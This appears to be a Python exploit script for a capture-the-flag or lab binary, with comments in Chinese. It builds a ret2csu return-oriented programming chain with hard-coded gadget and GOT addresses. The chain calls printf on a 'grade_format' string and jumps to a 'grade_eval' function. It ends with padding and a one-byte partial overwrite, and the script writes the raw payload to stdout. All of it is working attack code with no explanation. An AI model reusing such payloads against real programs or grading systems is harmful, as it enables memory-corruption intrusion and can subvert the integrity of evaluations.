#!/usr/bin/env python3
import sys, struct

csu_pop  = 0x40189a   # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
csu_call = 0x401880
printf_got = 0x602028
grade_format = 0x4018c8
grade_eval = 0x401677

chain = [
    csu_pop,
    0,             # rbx
    1,             # rbp（循环 1 次）
    printf_got,    # r12 → call *(%r12) = printf
    grade_format,  # r13d → edi = 格式串地址
    0,             # r14 → rsi
    0,             # r15 → rdx
    csu_call,
    0,             # add rsp, 8 跳过
    0, 0, 0, 0, 0, 0,  # pop rbx/rbp/r12/r13/r14/r15
    grade_eval,    # printf 返回后跳这里（或任意安全地址）
]

payload  = b"".join(struct.pack("<Q", v) for v in chain)
payload  = payload.ljust(128, b"A")
payload += b"B" * 128
payload += b"\xa8"

sys.stdout.buffer.write(payload)